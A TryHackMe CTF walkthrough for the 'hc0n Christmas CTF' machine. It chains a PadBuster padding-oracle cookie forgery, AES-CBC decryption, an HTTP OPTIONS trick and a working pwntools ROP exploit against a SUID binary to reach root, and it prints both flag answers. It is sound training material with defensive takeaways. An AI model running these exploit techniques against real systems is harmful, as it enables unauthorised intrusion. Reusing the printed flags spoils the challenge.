# hc0n Christmas CTF

![110 hc0n Christmas CTF](../assets/hc0nchristmasctf.jpg)

- **Room:** https://tryhackme.com/room/hc0nchristmasctf
- **Difficulty:** Hard
- **Duration:** 120 min
- **Type:** CTF — boot2root machine, user and root flags, no clues
- **Creators:** @_stuxnet & @d4mianwayne
- **Official description:** "hackt the planet"

## Learning objectives

- Enumerate a web server and mine `robots.txt` for usernames and hidden artefacts.
- Exploit a CBC padding oracle with PadBuster to forge an administrator session cookie without knowing the encryption key.
- Combine a leaked AES secret key, a runic-text IV, and a ciphertext on a second port to recover an SSH username.
- Decompile an APK to confirm how/where a ciphertext is used.
- Recover password parts via an HTTP `OPTIONS` request and reverse engineering a small binary.
- Exploit a root-SUID 64-bit binary with a buffer overflow and a ROP chain calling `execve("/bin/sh", 0, 0)`.

## Tools used

OpenVPN (or AttackBox), Nmap, Gobuster, a browser (cookie storage/devtools), PadBuster, an APK decompiler (e.g. jadx/apktool), Burp Suite (Repeater) or curl, an AES-CBC decryptor (CyberChef/OpenSSL/Python), IDA/Ghidra/radare2, GDB (optionally PEDA), Metasploit `pattern_create.rb`/`pattern_offset.rb`, ROPgadget, Python with pwntools, and SSH.

## Diagrams

### The attack chain — padding oracle to root

```mermaid
flowchart LR
    A[Nmap<br/>22 / 80 / 8080] --> B[Gobuster<br/>robots.txt, /admin,<br/>/hide-folders]
    B --> C[Register account<br/>hcon cookie]
    C --> D[PadBuster padding oracle<br/>forge administrator cookie]
    D --> E[Admin page<br/>AES secret key + APK]
    E --> F[Port 8080 ciphertext<br/>+ runic IV]
    F --> G[AES-CBC decrypt<br/>SSH username]
    G --> H[Password part 1<br/>OPTIONS /hide-folders/1]
    H --> I[Password part 2<br/>RE binary in /hide-folders/2]
    I --> J[SSH user<br/>user flag]
    J --> K[SUID hc0n binary<br/>BOF + ROP execve]
    K --> L[root<br/>root flag]
```

*Diagram: no single bug gets you in — each stage (oracle, crypto, HTTP method, RE, pwn) hands the next one its missing piece. Diagram created for this writeup.*

### Where each credential piece comes from

```mermaid
flowchart TD
    A[SSH username] --> A1[AES-CBC decrypt of<br/>port 8080 ciphertext]
    A1 --> A2[Secret key: admin page<br/>after forged cookie]
    A1 --> A3[IV: iv.png runic text<br/>THEIVFORINGEOAEY]
    B[SSH password] --> B1[Part 1: OPTIONS request<br/>to /hide-folders/1]
    B --> B2[Part 2: run binary from<br/>/hide-folders/2 with<br/>hardcoded credentials]
```

*Diagram: the username is encrypted, the password is split — both halves must be collected before SSH will work. Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP. The room notes the challenge may take up to 5 minutes to boot and configure. Only scan targets you are authorised to test.

### 1. Reconnaissance

```bash
nmap -A -v <TARGET_IP>
```

Three open TCP ports: 22 (SSH), 80 (Apache HTTP), and 8080 (another HTTP service). Port 80 is a contest page for the h-c0n Hackplayers' Conference.

### 2. Web enumeration — robots.txt, /admin, /hide-folders

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/dirbuster/wordlists/directory-list-2.3-medium.txt
```

Interesting finds: `robots.txt`, `/admin`, and `/hide-folders`. `robots.txt` reveals the administrator username and points to an `iv.png` image with a Cicada 3301 hint — note both and move on; the IV matters later.

### 3. Register and inspect the session cookie

Register a normal account from the main page (top-left link). Note: after logging out you cannot log back into that account — you would have to register a fresh one, so keep the session alive.

The logged-in session is carried in a cookie named `hcon` whose value is Base64-looking and ends in padding (`%3D` = `=` when URL-decoded) — the tell-tale shape of CBC-encrypted data with PKCS padding, and the login page acts as a padding oracle: it responds differently depending on whether decrypted padding is valid.

### 4. Padding oracle — forge an administrator cookie with PadBuster

A padding oracle lets you decrypt, and more importantly here *encrypt* (forge), CBC ciphertext byte-by-byte without the key, by using the server's valid/invalid-padding responses. Copy your `hcon` cookie value from browser storage (F12), then forge a cookie whose plaintext is the administrator identity (`administrator` is the admin username from `robots.txt`, followed by the room's expected suffix):

```bash
padbuster http://<TARGET_IP>/login.php <COOKIE_VALUE> 8 \
  --cookies hcon=<COOKIE_VALUE> --encoding 0 \
  -plaintext user=administratorhc0nwithyhackme
```

Block size `8`, encoding `0` (Base64). Choose option 2 when PadBuster prompts. This takes a while — it is thousands of oracle queries. Replace your browser's `hcon` cookie with the forged value PadBuster outputs and refresh: you are now administrator, and the admin page reveals the **AES secret key**.

### 5. The APK in /admin — confirming AES-CBC on port 8080

The admin page mentions an Android package; download the APK from `/admin` and decompile it (jadx/apktool). It confirms the scheme: the ciphertext lives on **port 8080** and it is **AES-CBC**. The APK itself contains nothing else you need — it just justifies the key/IV hunt. Fetch the Base64 ciphertext:

```bash
curl http://<TARGET_IP>:8080/
```

### 6. The IV — runic text in iv.png

`robots.txt` pointed at `iv.png` with a Cicada 3301 hint. The image contains runic text; translating it with the Cicada 3301 runic alphabet gives the 16-byte IV:

```text
THEIVFORINGEOAEY
```

### 7. Decrypt — the SSH username

Now you have all three pieces: ciphertext (8080), secret key (admin page), IV (runic image). Decrypt AES-CBC (CyberChef, OpenSSL, or Python all work):

```bash
# Example shape — use the key exactly as shown on the admin page
echo '<BASE64_CIPHERTEXT>' | base64 -d | \
  openssl enc -d -aes-128-cbc -K <KEY_HEX> -iv <IV_HEX>
```

The plaintext is the **SSH username**. The password is still missing — it is split in two.

### 8. Password part 1 — HTTP OPTIONS on /hide-folders/1

Visit `/hide-folders/1`: a normal GET returns **405 Method Not Allowed**. Send the request to Burp Repeater (or use curl) and change the method to `OPTIONS`:

```bash
curl -i -X OPTIONS http://<TARGET_IP>/hide-folders/1
```

The response contains the **first part of the SSH password**.

### 9. Password part 2 — reverse-engineer the binary in /hide-folders/2

`/hide-folders/2` holds a small binary. Download it and open it in IDA/Ghidra/radare2 — a username and password are hardcoded in plain sight. Run the binary and enter those credentials; it prints the **second part of the SSH password**. Concatenate both parts.

### 10. SSH in — user flag

```bash
ssh <SSH_USERNAME>@<TARGET_IP>
# password = part1 + part2
ls -la
cat user.txt   # adjust to the flag file in the home directory
```

**Answer — user flag: `thm{hc0n_christmas_2019!!!}` (Verify in lab — single-source value, see note below).**

### 11. Root — buffer overflow + ROP in the SUID `hc0n` binary

The user's home directory contains a binary named `hc0n` with the root SUID bit. Copy it to your machine (scp) and analyse locally.

Crash it first — 200 `A`s segfault it, confirming a stack buffer overflow in a 64-bit binary:

```bash
python3 -c "print('A'*200)" > A.in
gdb -q ./hc0n
(gdb) r < A.in
# SIGSEGV
```

Find the RIP offset with a Metasploit cyclic pattern (on 64-bit, read the saved RBP value at crash, e.g. `0x6241376241366241`, and feed it to `pattern_offset.rb`):

```bash
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 200
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -q 0x6241376241366241
# offset 48, + 8 bytes saved-RBP padding = 56 bytes before RIP
```

Verify control of RIP with a dummy return address, then build a ROP chain. Find gadgets with ROPgadget (`pop rax`, `pop rdi`, `pop rsi`, `pop rdx`, a `/bin/sh` string, and a `syscall` instruction — all present in the binary, at fixed non-PIE addresses) and call `execve("/bin/sh", 0, 0)` (syscall 59). A pwntools script over SSH:

```python
from pwn import *

HOST = "<TARGET_IP>"
PORT = 22

def exploit(r):
    pop_rax = 0x40061f
    pop_rdi = 0x400604
    pop_rsi = 0x40060d
    pop_rdx = 0x400616
    bin_sh  = 0x4006f8
    syscall = 0x4005fa

    payload  = b"A" * 56
    payload += p64(pop_rax) + p64(59)      # execve
    payload += p64(pop_rdi) + p64(bin_sh)  # "/bin/sh"
    payload += p64(pop_rsi) + p64(0x0)     # argv = NULL
    payload += p64(pop_rdx) + p64(0x0)     # envp = NULL
    payload += p64(syscall)

    print(r.recvline())
    r.sendline(payload)
    r.interactive()

if __name__ == "__main__":
    r = ssh(host=HOST, port=PORT, user="<SSH_USERNAME>", password="<SSH_PASSWORD>")
    s = r.run("./hc0n")
    exploit(s)
```

Because the binary is SUID root, the spawned shell is root:

```bash
id
# uid=0(root) ...
cat /root/root.txt
```

**Answer — root flag: `thm{3xplo1t_my_m1nd}` (Verify in lab — single-source value, see note below).**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | What is the user flag? | `thm{hc0n_christmas_2019!!!}` (Verify in lab) |
| 1 | What is the root flag? | `thm{3xplo1t_my_m1nd}` (Verify in lab) |

Note: Verification — slug `hc0nchristmasctf`, creators @_stuxnet & @d4mianwayne, boot2root, "hackt the planet", and the 2 official questions verified against the room text as reproduced publicly; difficulty Hard and duration 120 min verified against the completed-room card. Caveats: the full chain (ports 22/80/8080; `robots.txt`/`/admin`/`/hide-folders`; PadBuster plaintext `user=administratorhc0nwithyhackme`, block size 8, encoding 0, option 2; secret key on the admin page; APK confirming AES-CBC ciphertext on 8080; runic IV `THEIVFORINGEOAEY`; decrypt gives SSH username only; password part 1 via `OPTIONS` on `/hide-folders/1`, part 2 by running the `/hide-folders/2` binary with its hardcoded credentials; SUID `hc0n`, offset 56, ROP gadget addresses and `execve` chain above) comes from a detailed public walkthrough whose screenshots censor the secret key, SSH credentials, and both flags. Both flag values are printed by only one public source and could not be cross-checked against a second, so they are marked Verify in lab rather than claimed as confirmed. The walkthrough also mentions SROP as an alternative framing, but the working exploit it publishes is the plain ROP `execve` chain reproduced here. Exact flag file names/paths on the box should be confirmed with `ls -la` / `find` in the lab.

## Key takeaways

- **Unauthenticated CBC encryption is forgeable.** A padding oracle turns "encrypted cookie" into "attacker-chosen cookie" — here, straight to administrator. Use authenticated encryption (AEAD) or encrypt-then-MAC, and never leak padding validity in responses.
- **`robots.txt` is a treasure map.** It handed over the admin username and the IV location. It is not an access control.
- **Keys next to ciphertexts defeat the crypto.** The secret key sat on an admin page, the IV in a public image, and the ciphertext on an open port — AES-CBC itself was never broken.
- **APKs are documentation.** Decompiling the package confirmed the algorithm and where the ciphertext lived; client-side code always reveals the scheme.
- **405 is a hint, not a dead end.** `OPTIONS` (and other methods) can return content a GET cannot — always check allowed methods.
- **Hardcoded credentials in binaries are public.** Strings/RE recovered them instantly; never embed secrets in shipped binaries.
- **SUID + buffer overflow = root.** A root-SUID binary with an unbounded input and handy ROP gadgets (`/bin/sh` string included) is a designed escalation — audit SUID binaries, compile with stack canaries/PIE/NX, and drop SUID wherever possible.

## Sources

- Official room: https://tryhackme.com/room/hc0nchristmasctf
